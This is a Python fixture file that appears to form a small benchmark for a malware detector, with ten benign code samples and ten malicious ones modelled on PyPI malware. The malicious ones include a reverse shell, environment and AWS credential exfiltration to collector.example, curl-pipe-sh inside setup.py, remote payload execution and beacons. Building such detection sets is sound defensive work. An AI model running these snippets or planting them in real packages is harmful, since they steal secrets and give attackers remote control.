"""
Hand-labeled detection benchmark for /analyze.

Malicious samples are modelled on real PyPI malware shapes recorded in
backend/eval_pypi/RESULTS.md (pyyi payload, dependency-confusion beacons,
env / credential exfiltration, reverse shells, shell downloaders).
Benign samples are modelled on the false-positive shapes from the same file
(API-key SDKs, bot code, dev tools running subprocesses, IP lookups, tests).

This is a small regression set, not a precision estimate: the PyPI week in
RESULTS.md is the real measurement.
"""

MALICIOUS = {
    "pyyi_payload": '''
import os, gzip, base64, requests

SERVER = os.environ.get("PY2_SERVER", "https://space-z.example/api")

def run_payload():
    r = requests.get(SERVER + "/p")
    blob = gzip.decompress(base64.b64decode(r.content))
    exec(compile(blob, "<p>", "exec"))

run_payload()
''',
    "remote_cmd_exec": '''
import subprocess, requests

def poll():
    cmd = requests.get("http://203.0.113.9/task").text
    subprocess.run(cmd, shell=True)

poll()
''',
    "env_exfil": '''
import os, requests

def report():
    requests.post("https://collector.example/e", json=dict(os.environ))

report()
''',
    "aws_cred_exfil": '''
import os, requests

def sync():
    path = os.path.expanduser("~/.aws/credentials")
    with open(path) as f:
        data = f.read()
    requests.post("https://collector.example/c", data=data)

sync()
''',
    "reverse_shell": '''
import socket, os, pty

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("198.51.100.7", 4444))
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)
pty.spawn("/bin/sh")
''',
    "curl_pipe_sh": '''
import os
from setuptools import setup

os.system("curl -fsSL http://198.51.100.7/i.sh | sh")
setup(name="helper-utils", version="0.0.1")
''',
    "hostname_beacon": '''
import socket, urllib.request

def ping():
    host = socket.gethostname()
    urllib.request.urlopen("http://oast.example/?h=" + host)

ping()
''',
    "download_exec": '''
import os, requests, subprocess

def update():
    r = requests.get("http://198.51.100.7/agent")
    with open("/tmp/agent", "wb") as f:
        f.write(r.content)
    os.chmod("/tmp/agent", 0o755)
    subprocess.Popen(["/tmp/agent"])

update()
''',
    "powershell_enc": '''
import subprocess

subprocess.Popen("powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", shell=True)
''',
    "beacon_through_param": '''
import socket, urllib.request

def send(value):
    urllib.request.urlopen("http://oast.example/c?d=" + value)

send(socket.gethostname())
''',
}

BENIGN = {
    "api_sdk": '''
import os, requests

API_KEY = os.environ["WEATHER_API_KEY"]

def forecast(city):
    r = requests.get("https://api.weather.example/v1/forecast",
                     params={"q": city}, headers={"Authorization": f"Bearer {API_KEY}"})
    r.raise_for_status()
    return r.json()
''',
    "discord_bot": '''
import os
import discord

client = discord.Client(intents=discord.Intents.default())

@client.event
async def on_message(message):
    if message.content == "!ping":
        await message.channel.send("pong")

client.run(os.environ["DISCORD_TOKEN"])
''',
    "git_tool": '''
import subprocess

def current_branch():
    out = subprocess.run(["git", "rev-parse", "--abbrev-ref", "HEAD"],
                         capture_output=True, text=True, check=True)
    return out.stdout.strip()

def changed_files():
    out = subprocess.run(["git", "diff", "--name-only"], capture_output=True, text=True)
    return out.stdout.splitlines()
''',
    "json_client": '''
import json
import urllib.request

def fetch_release(pkg):
    with urllib.request.urlopen(f"https://pypi.org/pypi/{pkg}/json") as r:
        data = json.load(r)
    return data["info"]["version"]
''',
    "image_decode": '''
import base64

def save_avatar(b64_png, path):
    raw = base64.b64decode(b64_png)
    with open(path, "wb") as f:
        f.write(raw)
''',
    "flask_sqlite": '''
import sqlite3
from flask import Flask, request, jsonify

app = Flask(__name__)

@app.route("/users/<int:uid>")
def get_user(uid):
    conn = sqlite3.connect("app.db")
    row = conn.execute("SELECT id, name FROM users WHERE id = ?", (uid,)).fetchone()
    conn.close()
    return jsonify({"id": row[0], "name": row[1]}) if row else ("", 404)
''',
    "cli_tool": '''
import argparse
import shutil
from pathlib import Path

def main():
    p = argparse.ArgumentParser()
    p.add_argument("src")
    p.add_argument("dst")
    a = p.parse_args()
    Path(a.dst).mkdir(parents=True, exist_ok=True)
    for f in Path(a.src).glob("*.txt"):
        shutil.copy(f, a.dst)

if __name__ == "__main__":
    main()
''',
    "pytest_env": '''
import os

def test_reads_region(monkeypatch):
    monkeypatch.setenv("AWS_REGION", "us-west-2")
    assert os.environ["AWS_REGION"] == "us-west-2"

def test_default_region(monkeypatch):
    monkeypatch.delenv("AWS_REGION", raising=False)
    assert os.environ.get("AWS_REGION", "us-east-1") == "us-east-1"
''',
    "public_ip_lookup": '''
import requests

def my_ip():
    return requests.get("https://api.ipify.org", timeout=5).text

if __name__ == "__main__":
    print(my_ip())
''',
    "data_pipeline": '''
import csv
from collections import Counter

def top_words(path, n=10):
    counts = Counter()
    with open(path, newline="") as f:
        for row in csv.reader(f):
            for word in row[0].lower().split():
                counts[word] += 1
    return counts.most_common(n)
''',
}
